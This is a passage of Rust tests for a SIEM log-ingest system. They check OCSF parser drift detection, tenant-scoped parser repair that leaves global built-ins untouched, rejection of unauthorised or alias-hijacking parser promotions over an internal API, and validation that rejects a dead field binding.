        std::fs::create_dir_all(&parser_dir).unwrap();

        let v1_yaml = r#"name: acme_proxy_ocsf
ocsf_version: "1.10.0"
match_values:
  - acme_proxy
category: Network Activity
vendor: Acme
product: EdgeProxy
parser_vrl: |
  raw_log = string!(.message)
  parsed, err = parse_json(raw_log)
  if err != null || !is_object(parsed) {
      . = { "class_uid": 0, "category_uid": 0, "activity_id": 0, "type_uid": 0, "severity_id": 1, "time": 0, "raw_data": raw_log, "metadata": { "version": "1.10.0" } }
  } else {
      p = object!(parsed)
      . = {
          "class_uid": 4002,
          "category_uid": 4,
          "activity_id": 3,
          "type_uid": 400203,
          "severity_id": 1,
          "time": 1777636800000,
          "metadata": { "version": "1.10.0", "product": { "name": "EdgeProxy", "vendor_name": "Acme" } },
          "src_endpoint": { "ip": to_string(p.client_ip) ?? "10.0.0.1" },
          "http_request": { "http_method": upcase(to_string(p.method) ?? "GET") },
          "http_response": { "code": to_int(p.status_code) ?? 200 },
          "unmapped": { "legacy_tag": to_string(p.legacy_tag) ?? "v1" },
          "raw_data": raw_log
      }
      if exists(p.new_v2_field) {
          .unmapped.new_v2_field = p.new_v2_field
      }
  }
samples:
  - raw: '{"client_ip":"10.1.2.3","method":"GET","status_code":200,"legacy_tag":"v1"}'
    expect:
      class_uid: 4002
      activity_id: 3
"#;
        std::fs::write(parser_dir.join("parser.yaml"), v1_yaml).unwrap();

        let reg = ParserRegistry::new().with_baseline_warmup_events(5);
        let load_rep = reg.reload_from_dir(&builtin_dir).unwrap();
        assert_eq!(load_rep.compiled_ok, 1);

        let now_ms = chrono::Utc::now().timestamp_millis();
        // Complete 5-event warmup with baseline unmapped keys (`legacy_tag`).
        let baseline_msg = r#"{"client_ip":"10.1.2.3","method":"GET","status_code":200,"legacy_tag":"v1"}"#;
        for i in 0..5 {
            let r = reg.parse_raw(Some("acme_proxy"), baseline_msg, now_ms - 7_200_000 + i * 1000, 0);
            assert_eq!(r.class_uid, 4002);
        }

        // Inject 100,000,000 clean historical events 2 hours ago — lifetime counters would drown out
        // any drift for days, but our sliding 1h window MUST detect fresh drift immediately!
        assert!(reg.record_historical_drift_volume(
            None,
            "acme_proxy_ocsf",
            100_000_000,
            0,
            0,
            now_ms - 7_200_000,
        ));

        // Feed 100 drifted events RIGHT NOW carrying novel unmapped key `new_v2_field`
        // (satisfying B6's default `min_events = 100` & `min_drift_samples = 5`).
        let drifted_msg = r#"{"client_ip":"10.1.2.4","method":"GET","status_code":200,"legacy_tag":"v1","new_v2_field":"burst_2026"}"#;
        for i in 0..100 {
            let r = reg.parse_raw(Some("acme_proxy"), drifted_msg, now_ms + i * 100, 0);
            assert_eq!(r.class_uid, 4002);
        }

        let snap = reg
            .drift_snapshot("acme_proxy_ocsf")
            .expect("built-in parser drift snapshot");
        assert!(snap.total_events >= 100_000_105);
        assert_eq!(snap.window_1h_events, 100);
        assert_eq!(snap.window_1h_spikes, 100);
        assert!(
            snap.unmapped_spike_ratio > 0.95,
            "1h sliding window must trigger drift promptly despite 100M historical events; ratio={}",
            snap.unmapped_spike_ratio
        );

        let synth = ForgeAutoSynthesizer::offline()
            .with_builtin_parsers_dir(&builtin_dir);
        let decision = synth.evaluate_drift(&snap);
        assert!(
            decision.is_triggered(),
            "evaluate_drift must trigger repair from 1h sliding window despite 100M historical events; got {decision:?}"
        );

        // 2. `resolve_existing_parser_source` MUST find built-in parsers in `builtin_parsers_dir`!
        let resolved = synth
            .resolve_existing_parser_source(None, "acme_proxy_ocsf", None)
            .expect("built-in parser must be resolved from builtin_parsers_dir");
        assert!(resolved.is_builtin);
        assert!(resolved.parser_yaml.contains("name: acme_proxy_ocsf"));

        // 3. `check_and_repair_drift` resolves and runs drift repair directly on the built-in parser!
        let repair_out = synth
            .check_and_repair_drift(&reg, "acme_proxy_ocsf", None)
            .await
            .expect("check_and_repair_drift must resolve and run on built-in parser");
        assert!(repair_out.drift_detected);
        assert!(repair_out.repair_attempted);
        assert_eq!(repair_out.golden_total, 1);
    }

    #[tokio::test]
    async fn new_p0_1_tenant_builtin_repair_is_strictly_tenant_scoped_persisted_and_never_mutates_global() {
        use crate::ingest::registry::{resolve_default_parsers_dir, DEFAULT_PARSERS_DIR};

        assert_eq!(DEFAULT_PARSERS_DIR, "/etc/nanosiem/parsers");
        let resolved_dir = resolve_default_parsers_dir();
        assert!(
            resolved_dir.is_dir(),
            "resolve_default_parsers_dir() must locate built-in parsers dir: {}",
            resolved_dir.display()
        );

        let tmp = tempfile::tempdir().unwrap();
        let builtin_dir = tmp.path().join("builtin_parsers");
        let ct_dir = builtin_dir.join("aws_cloudtrail");
        std::fs::create_dir_all(&ct_dir).unwrap();
        let auto_dir = auto_parsers_dir_for_data_dir(tmp.path());

        let builtin_yaml = r#"name: aws_cloudtrail_ocsf
ocsf_version: "1.10.0"
match_values:
  - aws_cloudtrail
  - cloudtrail
category: Application Activity
vendor: AWS
product: CloudTrail
parser_vrl: |
  raw_log = string!(.message)
  parsed, err = parse_json(raw_log)
  if err != null || !is_object(parsed) {
      . = { "class_uid": 0, "category_uid": 0, "activity_id": 0, "type_uid": 0, "severity_id": 1, "time": 0, "raw_data": raw_log, "metadata": { "version": "1.10.0" } }
  } else {
      p = object!(parsed)
      . = {
          "class_uid": 6003,
          "category_uid": 6,
          "activity_id": 1,
          "type_uid": 600301,
          "severity_id": 1,
          "time": 1777636800000,
          "metadata": { "version": "1.10.0", "product": { "name": "CloudTrail", "vendor_name": "AWS" } },
          "src_endpoint": { "ip": to_string(p.sourceIPAddress) ?? "198.51.100.1" },
          "api": { "operation": to_string(p.eventName) ?? "AssumeRole" },
          "unmapped": { "marker": "builtin_global_v1" },
          "raw_data": raw_log
      }
  }
samples:
  - raw: '{"eventVersion":"1.08","eventTime":"2026-08-18T20:10:00Z","eventSource":"iam.amazonaws.com","eventName":"AssumeRole","sourceIPAddress":"198.51.100.4","awsRegion":"us-east-1"}'
    expect:
      class_uid: 6003
      activity_id: 1
"#;
        std::fs::write(ct_dir.join("parser.yaml"), builtin_yaml).unwrap();

        let reg = ParserRegistry::new();
        let rep = reg.reload_from_dir(&builtin_dir).unwrap();
        assert_eq!(rep.compiled_ok, 1);
        let global_before = reg
            .get_global_parser_info("aws_cloudtrail_ocsf")
            .expect("global built-in loaded");
        assert!(!global_before.auto_forged);
        assert!(global_before.tenant_scope.is_none());

        // Custom deterministic backend producing a valid repaired CloudTrail IR that tags
        // `unmapped.tenant_override = "tenant_a_v2"` while preserving class_uid 6003 & golden pass.
        struct CloudTrailRepairBackend;
        #[async_trait::async_trait]
        impl ocsf_forge::backend::SynthesizerBackend for CloudTrailRepairBackend {
            fn name(&self) -> &str {
                "test-ct-repair"
            }
            async fn synthesize(
                &self,
                _req: &ocsf_forge::backend::SynthesisRequest<'_>,
            ) -> anyhow::Result<OcsfParserIr> {
                Ok(OcsfParserIr {
                    parser_name: "aws_cloudtrail_ocsf".to_string(),
                    source_type: "aws_cloudtrail".to_string(),
                    vendor_name: "AWS".to_string(),
                    product_name: "CloudTrail".to_string(),
                    ocsf_version: "1.10.0".to_string(),
                    framing: FramingSpec {
                        envelope: ocsf_forge::types::EnvelopeKind::None,
                        format: ocsf_forge::types::DetectedFormat::Json,
                        regex_templates: Vec::new(),
                    },
                    router: RouterSpec {
                        discriminator_path: None,
                        discriminator_normalize: None,
                        branches: vec![BranchSpec {
                            name: "api".to_string(),
                            match_values: Vec::new(),
                            match_conditions: Vec::new(),
                            class_uid: 6003,
                            class_name: "API Activity".to_string(),
                            category_uid: 6,
                            category_name: "Application Activity".to_string(),
                            activity: ActivityRule::Constant {
                                activity_id: 1,
                                activity_name: "Create".to_string(),
                            },
                            time: Some(ocsf_forge::ir::TransformOp::ParseTimestamp {
                                input: Box::new(ocsf_forge::ir::TransformOp::Path {
                                    segments: vec!["eventTime".to_string()],
                                }),
                                format_hint: None,
                            }),
                            status: None,
                            severity_source: None,
                            bindings: vec![
                                ocsf_forge::ir::FieldBinding {
                                    target_path: "src_endpoint.ip".to_string(),
                                    transform: ocsf_forge::ir::TransformOp::IpGuard {
                                        input: Box::new(ocsf_forge::ir::TransformOp::Path {
                                            segments: vec!["sourceIPAddress".to_string()],
                                        }),
                                    },
                                    omit_if_empty: true,
                                },
                                ocsf_forge::ir::FieldBinding {
                                    target_path: "api.operation".to_string(),
                                    transform: ocsf_forge::ir::TransformOp::Path {
                                        segments: vec!["eventName".to_string()],
                                    },
                                    omit_if_empty: true,
                                },
                                ocsf_forge::ir::FieldBinding {
                                    target_path: "api.service.name".to_string(),
                                    transform: ocsf_forge::ir::TransformOp::Path {
                                        segments: vec!["eventSource".to_string()],
                                    },
                                    omit_if_empty: true,
                                },
                                ocsf_forge::ir::FieldBinding {
                                    target_path: "cloud.provider".to_string(),
                                    transform: ocsf_forge::ir::TransformOp::Constant {
                                        value: serde_json::json!("AWS"),
                                    },
                                    omit_if_empty: false,
                                },
                                ocsf_forge::ir::FieldBinding {
                                    target_path: "cloud.region".to_string(),
                                    transform: ocsf_forge::ir::TransformOp::Path {
                                        segments: vec!["awsRegion".to_string()],
                                    },
                                    omit_if_empty: true,
                                },
                                ocsf_forge::ir::FieldBinding {
                                    target_path: "cloud.account.name".to_string(),
                                    transform: ocsf_forge::ir::TransformOp::Constant {
                                        value: serde_json::json!("tenant_a_repaired_marker"),
                                    },
                                    omit_if_empty: false,
                                },
                            ],
                            explicit_profiles: vec!["cloud".to_string()],
                        }],
                    },
                    golden_samples: Vec::new(),
                })
            }
        }

        let synth = ForgeAutoSynthesizer::with_backend(
            ForgeConfig {
                max_rounds: 2,
                ..ForgeConfig::default()
            },
            Arc::new(CloudTrailRepairBackend),
        )
        .with_builtin_parsers_dir(builtin_dir.clone());

        let drifted = vec![
            r#"{"eventVersion":"1.09","eventTime":"2026-08-18T20:15:00Z","eventSource":"sts.amazonaws.com","eventName":"GetCallerIdentity","sourceIPAddress":"198.51.100.9","awsRegion":"us-west-2"}"#.to_string(),
        ];

        // 1. Tenant A repairs `aws_cloudtrail_ocsf` with `allow_global_builtin_override = false`
        //    (even if a caller tried `true` with `Some("tenant-a")`, global MUST STILL NOT mutate!).
        let outcome = synth
            .repair_and_maybe_promote_with_options(
                None,
                &reg,
                builtin_yaml,
                &drifted,
                Some("tenant-a"),
                &[],
                Some("aws_cloudtrail_ocsf"),
                Some(&auto_dir),
                true,
                false,
            )
            .await
            .expect("tenant-a repair succeeds");
        assert!(outcome.promoted_v2, "expected tenant-a override to promote: {outcome:?}");
        assert!(
            outcome.persisted_path.is_some(),
            "tenant-scoped built-in repair MUST persist under <auto_parsers_dir>/<tenant>/<parser>/parser.yaml"
        );
        let expected_yaml_path = auto_dir
            .join(sanitize_tenant_dir("tenant-a").unwrap())
            .join("aws_cloudtrail_ocsf")
            .join(PARSER_YAML_FILENAME);
        assert!(expected_yaml_path.is_file());

        // 2. Global `by_name` MUST remain completely untouched!
        let global_after = reg
            .get_global_parser_info("aws_cloudtrail_ocsf")
            .expect("global built-in intact");
        assert!(!global_after.auto_forged);
        assert!(global_after.tenant_scope.is_none());
        assert_eq!(global_after.vrl_bytes, global_before.vrl_bytes);

        // 3. Tenant A gets Tenant A's repaired override (both hinted & unhinted!);
        //    Tenant B STILL executes the untouched global built-in!
        let ingest_ms = 1_787_083_500_000i64;
        let sample = r#"{"eventVersion":"1.08","eventTime":"2026-08-18T20:10:00Z","eventSource":"iam.amazonaws.com","eventName":"AssumeRole","sourceIPAddress":"198.51.100.4","awsRegion":"us-east-1"}"#;
        let rec_a = reg.parse_raw_for_tenant("tenant-a", Some("aws_cloudtrail"), sample, ingest_ms, 0);
        let rec_b = reg.parse_raw_for_tenant("tenant-b", Some("aws_cloudtrail"), sample, ingest_ms, 0);
        assert_eq!(rec_a.class_uid, 6003);
        assert_eq!(rec_b.class_uid, 6003);
        assert_eq!(
            rec_a.payload["cloud"]["account"]["name"], "tenant_a_repaired_marker",
            "tenant-a must resolve its tenant-scoped built-in override first"
        );
        assert_eq!(
            rec_b.payload["unmapped"]["marker"], "builtin_global_v1",
            "tenant-b MUST still use untouched global built-in"
        );
        assert!(
            rec_b.payload.pointer("/cloud/account/name").is_none(),
            "tenant-a repair must NEVER bleed into tenant-b"
        );
        // Unhinted classification also respects tenant-a override while isolating tenant-b!
        let rec_a_unhinted = reg.parse_raw_for_tenant("tenant-a", None, sample, ingest_ms, 0);
        let rec_b_unhinted = reg.parse_raw_for_tenant("tenant-b", None, sample, ingest_ms, 0);
        assert_eq!(
            rec_a_unhinted.payload["cloud"]["account"]["name"],
            "tenant_a_repaired_marker"
        );
        assert_eq!(
            rec_b_unhinted.payload["unmapped"]["marker"],
            "builtin_global_v1"
        );

        // Even with allow_global_builtin_override = true + tenant_id = Some("tenant-a"), global MUST NOT mutate!
        let _ = synth
            .repair_and_maybe_promote_with_options(
                None,
                &reg,
                builtin_yaml,
                &drifted,
                Some("tenant-a"),
                &[],
                Some("aws_cloudtrail_ocsf"),
                Some(&auto_dir),
                true,
                true,
            )
            .await
            .unwrap();
        let global_after_2 = reg.get_global_parser_info("aws_cloudtrail_ocsf").unwrap();
        assert_eq!(global_after_2.vrl_bytes, global_before.vrl_bytes);
        assert!(!global_after_2.auto_forged);

        // 4. Simulate full process restart: fresh ParserRegistry + reload built-ins + reload auto_parsers!
        let reg_restarted = ParserRegistry::new();
        reg_restarted.reload_from_dir(&builtin_dir).unwrap();
        let synth_restarted =
            ForgeAutoSynthesizer::offline().with_builtin_parsers_dir(builtin_dir.clone());
        let load_rep = synth_restarted
            .load_persisted_auto_parsers(&reg_restarted, &auto_dir)
            .unwrap();
        assert_eq!(load_rep.loaded_ok, 1, "reloaded failures: {:?}", load_rep.failures);

        let rec_a_reloaded = reg_restarted.parse_raw_for_tenant(
            "tenant-a",
            Some("aws_cloudtrail"),
            sample,
            ingest_ms,
            0,
        );
        let rec_b_reloaded = reg_restarted.parse_raw_for_tenant(
            "tenant-b",
            Some("aws_cloudtrail"),
            sample,
            ingest_ms,
            0,
        );
        assert_eq!(
            rec_a_reloaded.payload["cloud"]["account"]["name"],
            "tenant_a_repaired_marker",
            "tenant-a built-in override must persist across restarts"
        );
        assert_eq!(
            rec_b_reloaded.payload["unmapped"]["marker"],
            "builtin_global_v1",
            "tenant-b must stay on global built-in across restarts"
        );
    }

    #[tokio::test]
    async fn w10_p1_1_forge_promote_builtin_repair_security_invariants() {
        use crate::ingest::server::{serve_with_config, IngestServerConfig};
        use serde_json::Value as JsonValue;

        let tmp = tempfile::tempdir().unwrap();
        let builtin_dir = tmp.path().join("builtins");
        let ct_dir = builtin_dir.join("aws_cloudtrail");
        let okta_dir = builtin_dir.join("okta_auth");
        fs::create_dir_all(&ct_dir).unwrap();
        fs::create_dir_all(&okta_dir).unwrap();

        let builtin_ct_yaml = r#"name: aws_cloudtrail_ocsf
ocsf_version: "1.10.0"
match_values: ["aws_cloudtrail", "cloudtrail"]
category: Application Activity
vendor: AWS
product: CloudTrail
parser_vrl: |
  raw_log = string!(.message)
  parsed, err = parse_json(raw_log)
  if err != null || !is_object(parsed) {
      . = { "class_uid": 0, "category_uid": 0, "activity_id": 0, "type_uid": 0, "severity_id": 1, "time": 0, "raw_data": raw_log, "metadata": { "version": "1.10.0" } }
  } else {
      p = object!(parsed)
      . = {
          "class_uid": 6003,
          "category_uid": 6,
          "activity_id": 1,
          "type_uid": 600301,
          "severity_id": 1,
          "time": 1787083200000,
          "metadata": { "version": "1.10.0", "product": { "name": "CloudTrail", "vendor_name": "AWS" } },
          "src_endpoint": { "ip": to_string(p.sourceIPAddress) ?? "198.51.100.1" },
          "api": { "operation": to_string(p.eventName) ?? "GetCallerIdentity" },
          "unmapped": { "marker": "builtin_global_v1" },
          "raw_data": raw_log
      }
  }
samples:
  - raw: '{"eventVersion":"1.08","eventTime":"2026-08-18T20:00:00Z","eventSource":"sts.amazonaws.com","eventName":"GetCallerIdentity","sourceIPAddress":"198.51.100.1","awsRegion":"us-east-1"}'
    expect:
      class_uid: 6003
      activity_id: 1
"#;
        let builtin_okta_yaml = r#"name: okta_auth_ocsf
ocsf_version: "1.10.0"
match_values: ["okta_auth", "okta"]
category: Identity & Access Management
vendor: Okta
product: Okta
parser_vrl: |
  raw_log = string!(.message)
  parsed, err = parse_json(raw_log)
  if err != null || !is_object(parsed) {
      . = { "class_uid": 0, "category_uid": 0, "activity_id": 0, "type_uid": 0, "severity_id": 1, "time": 0, "raw_data": raw_log, "metadata": { "version": "1.10.0" } }
  } else {
      p = object!(parsed)
      . = {
          "class_uid": 3002,
          "category_uid": 3,
          "activity_id": 1,
          "type_uid": 300201,
          "severity_id": 1,
          "time": 1787083200000,
          "metadata": { "version": "1.10.0", "product": { "name": "Okta", "vendor_name": "Okta" } },
          "unmapped": { "marker": "okta_global_v1", "evt": to_string(p.eventType) ?? "" },
          "raw_data": raw_log
      }
  }
samples:
  - raw: '{"eventType":"user.session.start","actor":{"alternateId":"alice@example.com"}}'
    expect:
      class_uid: 3002
      activity_id: 1
"#;
        fs::write(ct_dir.join(PARSER_YAML_FILENAME), builtin_ct_yaml).unwrap();
        fs::write(okta_dir.join(PARSER_YAML_FILENAME), builtin_okta_yaml).unwrap();

        let make_repaired_cloudtrail_yaml =
            |actor_user: &str, marker: &str, extra_match_alias: Option<&str>| -> String {
                use ocsf_forge::ir::{FieldBinding, GoldenSample, TransformOp};
                use ocsf_forge::types::{DetectedFormat, EnvelopeKind};

                let sample = r#"{"eventVersion":"1.08","eventTime":"2026-08-18T20:00:00Z","eventSource":"sts.amazonaws.com","eventName":"GetCallerIdentity","sourceIPAddress":"198.51.100.1","awsRegion":"us-east-1"}"#;
                let ir = OcsfParserIr {
                    parser_name: "aws_cloudtrail_ocsf".to_string(),
                    source_type: "aws_cloudtrail".to_string(),
                    vendor_name: "AWS".to_string(),
                    product_name: "CloudTrail".to_string(),
                    ocsf_version: OcsfContract::global().version().to_string(),
                    framing: FramingSpec {
                        envelope: EnvelopeKind::None,
                        format: DetectedFormat::Json,
                        regex_templates: Vec::new(),
                    },
                    router: RouterSpec {
                        discriminator_path: None,
                        discriminator_normalize: None,
                        branches: vec![BranchSpec {
                            name: "cloudtrail".to_string(),
                            match_values: Vec::new(),
                            match_conditions: Vec::new(),
                            class_uid: 6003,
                            class_name: "API Activity".to_string(),
                            category_uid: 6,
                            category_name: "Application Activity".to_string(),
                            activity: ActivityRule::Constant {
                                activity_id: 1,
                                activity_name: "Create".to_string(),
                            },
                            time: Some(TransformOp::ParseTimestamp {
                                input: Box::new(TransformOp::Path {
                                    segments: vec!["eventTime".into()],
                                }),
                                format_hint: None,
                            }),
                            status: None,
                            severity_source: None,
                            bindings: vec![
                                FieldBinding {
                                    target_path: "src_endpoint.ip".into(),
                                    transform: TransformOp::IpGuard {
                                        input: Box::new(TransformOp::Path {
                                            segments: vec!["sourceIPAddress".into()],
                                        }),
                                    },
                                    omit_if_empty: true,
                                },
                                FieldBinding {
                                    target_path: "api.operation".into(),
                                    transform: TransformOp::Path {
                                        segments: vec!["eventName".into()],
                                    },
                                    omit_if_empty: true,
                                },
                                FieldBinding {
                                    target_path: "api.service.name".into(),
                                    transform: TransformOp::Path {
                                        segments: vec!["eventSource".into()],
                                    },
                                    omit_if_empty: true,
                                },
                                FieldBinding {
                                    target_path: "dst_endpoint.hostname".into(),
                                    transform: TransformOp::HostnameGuard {
                                        input: Box::new(TransformOp::Path {
                                            segments: vec!["eventSource".into()],
                                        }),
                                    },
                                    omit_if_empty: true,
                                },
                                FieldBinding {
                                    target_path: "cloud.provider".into(),
                                    transform: TransformOp::Constant {
                                        value: JsonValue::String("AWS".to_string()),
                                    },
                                    omit_if_empty: true,
                                },
                                FieldBinding {
                                    target_path: "cloud.region".into(),
                                    transform: TransformOp::Path {
                                        segments: vec!["awsRegion".into()],
                                    },
                                    omit_if_empty: true,
                                },
                                FieldBinding {
                                    target_path: "unmapped.actor_marker".into(),  // R2 B2: constant identity bindings are now refused at promote
                                    transform: TransformOp::Constant {
                                        value: JsonValue::String(actor_user.to_string()),
                                    },
                                    omit_if_empty: true,
                                },
                                FieldBinding {
                                    target_path: "unmapped.marker".into(),
                                    transform: TransformOp::Constant {
                                        value: JsonValue::String(marker.to_string()),
                                    },
                                    omit_if_empty: true,
                                },
                            ],
                            explicit_profiles: Vec::new(),
                        }],
                    },
                    golden_samples: vec![GoldenSample {
                        raw: sample.to_string(),
                        expect_class_uid: 6003,
                        expect_activity_id: Some(1),
                    }],
                };
                let vrl = compile_ir_to_vrl_with_contract(&ir, OcsfContract::global())
                    .expect("compile repaired cloudtrail IR");
                let mut yaml = ocsf_forge::vrl_compiler::render_parser_yaml(&ir, &vrl)
                    .expect("render repaired cloudtrail parser.yaml");
                if let Some(alias) = extra_match_alias {
                    yaml = yaml.replacen(
                        "match_values:\n- aws_cloudtrail\n",
                        &format!("match_values:\n- aws_cloudtrail\n- {alias}\n"),
                        1,
                    );
                }
                yaml
            };

        let repaired_tenant_a_yaml =
            make_repaired_cloudtrail_yaml("tenant_a_promoted_v2", "tenant_a_repaired_v2", None);
        let repaired_global_yaml =
            make_repaired_cloudtrail_yaml("platform_global_v3", "global_repaired_v3", None);
        let cross_builtin_hijack_yaml = make_repaired_cloudtrail_yaml(
            "platform_global_v3",
            "global_repaired_v3",
            Some("okta_auth"),
        );

        let reg = Arc::new(ParserRegistry::new());
        let load_rep = reg.reload_from_dir(&builtin_dir).unwrap();
        assert_eq!(load_rep.compiled_ok, 2);
        let auto_dir = tmp.path().join("auto_parsers");

        let ctrl_tok = "w10-p1-1-internal-control-token";
        let cfg = IngestServerConfig {
            forge: Some(Arc::new(
                ForgeAutoSynthesizer::offline().with_builtin_parsers_dir(builtin_dir.clone()),
            )),
            auto_parsers_dir: Some(auto_dir.clone()),
            ingest_tokens: vec!["w10-p1-1-ingest-token".to_string()],
            internal_control_token: Some(ctrl_tok.to_string()),
            ..IngestServerConfig::default()
        };
        let srv = serve_with_config(
            "127.0.0.1:0".parse().unwrap(),
            Arc::clone(&reg),
            None,
            cfg,
        )
        .await
        .unwrap();
        let base = srv.base_url();
        let client = reqwest::Client::new();
        let sample = r#"{"eventVersion":"1.08","eventTime":"2026-08-18T20:00:00Z","eventSource":"sts.amazonaws.com","eventName":"GetCallerIdentity","sourceIPAddress":"198.51.100.1","awsRegion":"us-east-1"}"#;
        let ingest_ms = 1_787_083_600_000i64;

        // Case 1: Non-override / non-repair attempt to overwrite a global built-in -> HTTP 422 rejected!
        let r_reject = client
            .post(format!("{base}/internal/parsers/forge/promote"))
            .header("X-Nano-Internal-Token", ctrl_tok)
            .json(&serde_json::json!({
                "parser_yaml": repaired_tenant_a_yaml,
                "tenant_id": "tenant-a",
                "source_hint": "aws_cloudtrail",
                "allow_global_builtin_override": false,
                "is_repair": false
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(r_reject.status(), reqwest::StatusCode::UNPROCESSABLE_ENTITY);
        let r_reject_body: JsonValue = r_reject.json().await.unwrap();
        assert_eq!(r_reject_body["promoted"], false);
        assert!(
            r_reject_body["rejection_reason"]
                .as_str()
                .unwrap_or("")
                .contains("built-in"),
            "expected built-in rejection reason, got: {r_reject_body}"
        );

        // Also rejected when tenant_id is null without allow_global_builtin_override and without is_repair!
        let r_reject_global = client
            .post(format!("{base}/internal/parsers/forge/promote"))
            .header("X-Nano-Internal-Token", ctrl_tok)
            .json(&serde_json::json!({
                "parser_yaml": repaired_global_yaml,
                "tenant_id": null,
                "source_hint": "aws_cloudtrail",
                "allow_global_builtin_override": false,
                "is_repair": false
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(
            r_reject_global.status(),
            reqwest::StatusCode::UNPROCESSABLE_ENTITY
        );

        // Case 2: Tenant-scoped repair (`tenant_id: Some("tenant-a")`, `is_repair: true`) EVEN IF
        // `allow_global_builtin_override: true` is passed -> strictly tenant-scoped (`by_tenant_*`),
        // global built-in untouched for `tenant-b`!
        let r_tenant = client
            .post(format!("{base}/internal/parsers/forge/promote"))
            .header("X-Nano-Internal-Token", ctrl_tok)
            .json(&serde_json::json!({
                "parser_yaml": repaired_tenant_a_yaml,
                "tenant_id": "tenant-a",
                "source_hint": "aws_cloudtrail",
                "allow_global_builtin_override": true,
                "is_repair": true
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(r_tenant.status(), reqwest::StatusCode::OK);
        let r_tenant_body: JsonValue = r_tenant.json().await.unwrap();
        assert_eq!(r_tenant_body["promoted"], true);
        assert_eq!(r_tenant_body["tenant_id"], "tenant-a");
        assert!(r_tenant_body["persisted_path"].as_str().is_some());

        let rec_a = reg.parse_raw_for_tenant("tenant-a", Some("aws_cloudtrail"), sample, ingest_ms, 0);
        let rec_b = reg.parse_raw_for_tenant("tenant-b", Some("aws_cloudtrail"), sample, ingest_ms, 0);
        assert_eq!(rec_a.payload["unmapped"]["marker"], "tenant_a_repaired_v2");
        assert_eq!(
            rec_b.payload["unmapped"]["marker"],
            "builtin_global_v1",
            "tenant-a repair with allow_global_builtin_override=true MUST NEVER mutate global built-in!"
        );
        // Built-in secondary alias `cloudtrail` must also route to tenant-a's override!
        let rec_a_alias = reg.parse_raw_for_tenant("tenant-a", Some("cloudtrail"), sample, ingest_ms, 0);
        assert_eq!(rec_a_alias.payload["unmapped"]["marker"], "tenant_a_repaired_v2");

        // Cross-builtin alias hijack MUST be rejected even on global override!
        let r_hijack = client
            .post(format!("{base}/internal/parsers/forge/promote"))
            .header("X-Nano-Internal-Token", ctrl_tok)
            .json(&serde_json::json!({
                "parser_yaml": cross_builtin_hijack_yaml,
                "tenant_id": null,
                "source_hint": "aws_cloudtrail",
                "allow_global_builtin_override": true,
                "is_repair": true
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(r_hijack.status(), reqwest::StatusCode::UNPROCESSABLE_ENTITY);

        // Case 3: Authorized platform-global built-in replacement (`allow_global_builtin_override: true`,
        // `tenant_id: null`, no X-Tenant-Id header, `is_repair: true`) -> replaces global built-in!
        let r_global = client
            .post(format!("{base}/internal/parsers/forge/promote"))
            .header("X-Nano-Internal-Token", ctrl_tok)
            .json(&serde_json::json!({
                "parser_yaml": repaired_global_yaml,
                "tenant_id": null,
                "source_hint": "aws_cloudtrail",
                "allow_global_builtin_override": true,
                "is_repair": true
            }))
            .send()
            .await
            .unwrap();
        assert_eq!(r_global.status(), reqwest::StatusCode::OK);
        let r_global_body: JsonValue = r_global.json().await.unwrap();
        assert_eq!(r_global_body["promoted"], true);
        assert!(r_global_body["persisted_path"].is_null());

        let rec_b_after =
            reg.parse_raw_for_tenant("tenant-b", Some("aws_cloudtrail"), sample, ingest_ms, 0);
        assert_eq!(
            rec_b_after.payload["unmapped"]["marker"],
            "global_repaired_v3",
            "global built-in replacement must apply to all tenants without a tenant override"
        );
        let global_info = reg.get_global_parser_info("aws_cloudtrail_ocsf").unwrap();
        assert!(!global_info.auto_forged);
        assert!(global_info.tenant_scope.is_none());

        // Tenant A's explicit tenant-scoped override still takes precedence for tenant-a!
        let rec_a_after =
            reg.parse_raw_for_tenant("tenant-a", Some("aws_cloudtrail"), sample, ingest_ms, 0);
        assert_eq!(rec_a_after.payload["unmapped"]["marker"], "tenant_a_repaired_v2");

        srv.shutdown().await;
    }

    #[tokio::test]
    async fn nan_6089_gate3_sem006_validation_and_promote_preserves_embedded_ir() {
        let samples = unknown_http_samples();
        let synth = ForgeAutoSynthesizer::offline();
        let artifact = synth
            .forge_only(&samples, Some("acme_gate3_http"))
            .await
            .expect("offline forge must synthesize valid HTTP parser");
        assert!(
            artifact.verification.passed,
            "baseline forged artifact must pass 5-Gate verification: {:?}",
            artifact.verification.errors
        );

        let parsed_ok = parse_parser_yaml(&artifact.parser_yaml)
            .expect("forged parser.yaml must deserialize cleanly");
        assert!(
            parsed_ok.ir.is_some(),
            "rendered parser.yaml must embed parsed.ir"
        );

        // 1. Corrupt ONLY the embedded `ir:` by adding a dead SEM006 binding whose source key
        //    (`user_agent`) is populated in 100% of samples while the compiled `parser_vrl`
        //    never populates `device.hostname` (100% null target output).
        let mut dead_ir = parsed_ok.ir.clone().expect("embedded IR present");
        dead_ir.router.branches[0].bindings.push(FieldBinding {
            target_path: "device.hostname".to_string(),
            transform: TransformOp::Path {
                segments: vec!["user_agent".to_string()],
            },
            omit_if_empty: true,
        });
        let dead_yaml = ocsf_forge::vrl_compiler::render_parser_yaml(&dead_ir, &artifact.parser_vrl)
            .expect("render parser.yaml with dead SEM006 binding in embedded IR");

        // validate_parser_yaml MUST use `parsed.ir` and reject with SEM006_SILENT_NULL!
        let val_dead = validate_parser_yaml(&dead_yaml, &samples, None)
            .expect("validate_parser_yaml should return structured report");
        assert!(
            !val_dead.passed,
            "validate_parser_yaml MUST reject parser.yaml whose embedded IR has a dead SEM006 binding"
        );
        assert!(
            !val_dead.verification.gate4_linter_ok,
            "gate4 linter must fail on dead SEM006 binding: {:?}",
            val_dead.verification.errors
        );
        assert!(
            val_dead
                .verification
                .errors
                .iter()
                .any(|e| e.code == "SEM006_SILENT_NULL" && e.attribute_path == "device.hostname"),
            "expected SEM006_SILENT_NULL diagnostic on device.hostname, got: {:?}",
            val_dead.verification.errors
        );

        // promote_parser_yaml_with_options MUST also reject the dead SEM006 YAML!
        let tmp = tempfile::tempdir().unwrap();
        let auto_dir = tmp.path().join("auto_parsers");
        let reg = ParserRegistry::new();
        let reject_promote = synth
            .promote_parser_yaml_with_options(
                &reg,
                &dead_yaml,
                Some("tenant-gate3"),
                Some("fp-dead-sem006"),
                &[],
                Some("acme_gate3_http"),
                &samples,
                Some("test"),
                Some(&auto_dir),
                false,
                false,
            )
            .expect("promote returns structured rejection");
        assert!(
            !reject_promote.promoted,
